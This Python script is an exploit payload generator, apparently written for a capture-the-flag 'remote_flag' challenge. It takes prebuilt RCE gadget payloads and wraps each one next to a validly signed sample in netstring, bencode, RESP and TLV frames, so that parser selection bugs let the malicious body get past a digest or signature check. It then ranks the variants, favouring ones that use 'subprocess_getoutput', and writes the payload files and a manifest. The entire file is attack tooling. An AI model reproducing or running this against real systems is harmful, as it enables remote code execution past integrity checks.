#!/usr/bin/env python3
"""Build a compact queue for length-prefixed/framed inner parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import struct
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-length-prefixed-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def net(value: bytes) -> bytes:
    return str(len(value)).encode("ascii") + b":" + value + b","


def ben(value: bytes) -> bytes:
    return str(len(value)).encode("ascii") + b":" + value


def bdict(payload_key: bytes, digest_key: bytes, payload_value: bytes, digest_value: bytes) -> bytes:
    return b"d" + ben(payload_key) + ben(payload_value) + ben(digest_key) + ben(digest_value) + b"e"


def resp_bulk(value: bytes) -> bytes:
    return b"$" + str(len(value)).encode("ascii") + b"\r\n" + value + b"\r\n"


def resp_array(values: list[bytes]) -> bytes:
    return b"*" + str(len(values)).encode("ascii") + b"\r\n" + b"".join(resp_bulk(value) for value in values)


def ascii_tlv(tag: bytes, value: bytes) -> bytes:
    return tag + b":" + str(len(value)).encode("ascii") + b":" + value + b"\n"


def binary_tlv(tag: bytes, value: bytes) -> bytes:
    tag = tag[:8]
    return struct.pack(">B", len(tag)) + tag + struct.pack(">I", len(value)) + value


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    family = str(rec.get("frame_family", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern:
        value += 70
    if "rce_then_valid" in pattern or "active_current" in pattern:
        value += 35
    if family in {"netstring", "bencode", "resp"}:
        value += 25
    if "full_inner" in pattern or "duplicate" in pattern:
        value += 20
    value -= int(rec.get("body_len", 0)) // 650
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"family:{rec.get('frame_family')}",
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, bytes]]:
    fieldsets = [
        ("save_digest", b"save", b"digest"),
        ("payload_sig", b"payload", b"sig"),
        ("data_hash", b"data", b"hash"),
    ]
    rows: list[tuple[str, str, str, bytes]] = []
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest
    for fieldset, payload_key, digest_key in fieldsets:
        valid_net = net(payload_key) + net(valid_b64) + net(digest_key) + net(valid_digest)
        rce_net = net(payload_key) + net(rce_b64) + net(digest_key) + net(valid_digest)
        rows.extend(
            [
                ("netstring", "net_kv_valid_then_rce", fieldset, valid_net + rce_net),
                ("netstring", "net_kv_rce_then_valid", fieldset, rce_net + valid_net),
                (
                    "netstring",
                    "net_active_next",
                    fieldset,
                    net(b"current") + net(valid_inner) + net(b"next") + net(rce_inner) + net(b"active") + net(b"next"),
                ),
                (
                    "netstring",
                    "net_active_current",
                    fieldset,
                    net(b"next") + net(rce_inner) + net(b"current") + net(valid_inner) + net(b"active") + net(b"current"),
                ),
            ]
        )

        valid_bdict = bdict(payload_key, digest_key, valid_b64, valid_digest)
        rce_bdict = bdict(payload_key, digest_key, rce_b64, valid_digest)
        rows.extend(
            [
                (
                    "bencode",
                    "bencode_duplicate_valid_then_rce",
                    fieldset,
                    b"d" + ben(payload_key) + ben(valid_b64) + ben(digest_key) + ben(valid_digest) + ben(payload_key) + ben(rce_b64) + ben(digest_key) + ben(valid_digest) + b"e",
                ),
                (
                    "bencode",
                    "bencode_duplicate_rce_then_valid",
                    fieldset,
                    b"d" + ben(payload_key) + ben(rce_b64) + ben(digest_key) + ben(valid_digest) + ben(payload_key) + ben(valid_b64) + ben(digest_key) + ben(valid_digest) + b"e",
                ),
                ("bencode", "bencode_list_valid_then_rce", fieldset, b"l" + valid_bdict + rce_bdict + b"e"),
                ("bencode", "bencode_list_rce_then_valid", fieldset, b"l" + rce_bdict + valid_bdict + b"e"),
                (
                    "bencode",
                    "bencode_active_next",
                    fieldset,
                    b"d" + ben(b"current") + valid_bdict + ben(b"next") + rce_bdict + ben(b"active") + ben(b"next") + b"e",
                ),
                (
                    "bencode",
                    "bencode_active_current",
                    fieldset,
                    b"d" + ben(b"next") + rce_bdict + ben(b"current") + valid_bdict + ben(b"active") + ben(b"current") + b"e",
                ),
            ]
        )

        valid_resp = resp_array([payload_key, valid_b64, digest_key, valid_digest])
        rce_resp = resp_array([payload_key, rce_b64, digest_key, valid_digest])
        rows.extend(
            [
                ("resp", "resp_array_valid_then_rce", fieldset, valid_resp + rce_resp),
                ("resp", "resp_array_rce_then_valid", fieldset, rce_resp + valid_resp),
                (
                    "resp",
                    "resp_duplicate_fields_valid_then_rce",
                    fieldset,
                    resp_array([payload_key, valid_b64, digest_key, valid_digest, payload_key, rce_b64, digest_key, valid_digest]),
                ),
                (
                    "resp",
                    "resp_duplicate_fields_rce_then_valid",
                    fieldset,
                    resp_array([payload_key, rce_b64, digest_key, valid_digest, payload_key, valid_b64, digest_key, valid_digest]),
                ),
                ("resp", "resp_nested_valid_then_rce", fieldset, resp_array([b"current", valid_inner, b"next", rce_inner, b"active", b"next"])),
                ("resp", "resp_nested_rce_then_valid", fieldset, resp_array([b"next", rce_inner, b"current", valid_inner, b"active", b"current"])),
            ]
        )

        valid_ascii = ascii_tlv(payload_key, valid_b64) + ascii_tlv(digest_key, valid_digest)
        rce_ascii = ascii_tlv(payload_key, rce_b64) + ascii_tlv(digest_key, valid_digest)
        valid_binary = binary_tlv(payload_key, valid_b64) + binary_tlv(digest_key, valid_digest)
        rce_binary = binary_tlv(payload_key, rce_b64) + binary_tlv(digest_key, valid_digest)
        rows.extend(
            [
                ("ascii_tlv", "ascii_tlv_valid_then_rce", fieldset, valid_ascii + rce_ascii),
                ("ascii_tlv", "ascii_tlv_rce_then_valid", fieldset, rce_ascii + valid_ascii),
                ("binary_tlv", "binary_tlv_valid_then_rce", fieldset, valid_binary + rce_binary),
                ("binary_tlv", "binary_tlv_rce_then_valid", fieldset, rce_binary + valid_binary),
            ]
        )

    rows.extend(
        [
            ("netstring", "net_full_inner_valid_then_rce", "inner", net(valid_inner) + net(rce_inner)),
            ("netstring", "net_full_inner_rce_then_valid", "inner", net(rce_inner) + net(valid_inner)),
            ("bencode", "bencode_full_inner_list_valid_then_rce", "inner", b"l" + ben(valid_inner) + ben(rce_inner) + b"e"),
            ("bencode", "bencode_full_inner_list_rce_then_valid", "inner", b"l" + ben(rce_inner) + ben(valid_inner) + b"e"),
            (
                "bencode",
                "bencode_full_inner_duplicate_valid_then_rce",
                "inner",
                b"d" + ben(b"inner") + ben(valid_inner) + ben(b"inner") + ben(rce_inner) + b"e",
            ),
            (
                "bencode",
                "bencode_full_inner_duplicate_rce_then_valid",
                "inner",
                b"d" + ben(b"inner") + ben(rce_inner) + ben(b"inner") + ben(valid_inner) + b"e",
            ),
            ("resp", "resp_full_inner_valid_then_rce", "inner", resp_array([valid_inner]) + resp_array([rce_inner])),
            ("resp", "resp_full_inner_rce_then_valid", "inner", resp_array([rce_inner]) + resp_array([valid_inner])),
            ("ascii_tlv", "ascii_tlv_full_inner_valid_then_rce", "inner", ascii_tlv(b"inner", valid_inner) + ascii_tlv(b"inner", rce_inner)),
            ("ascii_tlv", "ascii_tlv_full_inner_rce_then_valid", "inner", ascii_tlv(b"inner", rce_inner) + ascii_tlv(b"inner", valid_inner)),
            ("binary_tlv", "binary_tlv_full_inner_valid_then_rce", "inner", binary_tlv(b"inner", valid_inner) + binary_tlv(b"inner", rce_inner)),
            ("binary_tlv", "binary_tlv_full_inner_rce_then_valid", "inner", binary_tlv(b"inner", rce_inner) + binary_tlv(b"inner", valid_inner)),
        ]
    )
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for frame_family, pattern_name, fieldset, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_{frame_family}_{pattern_name}_{fieldset}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_length_prefixed",
                    "rce_variant": variant_name,
                    "frame_family": frame_family,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE base64 are encoded as netstrings, bencode, RESP arrays, or ASCII/binary TLV frames to target length-prefixed parser selection bugs",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["selected_file"] = str(dst.relative_to(HERE))
        rec["inner_length_prefixed_rank"] = idx
        rec["inner_length_prefixed_score"] = score(rec)
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "frame_families": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("frame_families", str(rec.get("frame_family"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key] = counts[bucket].get(key, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
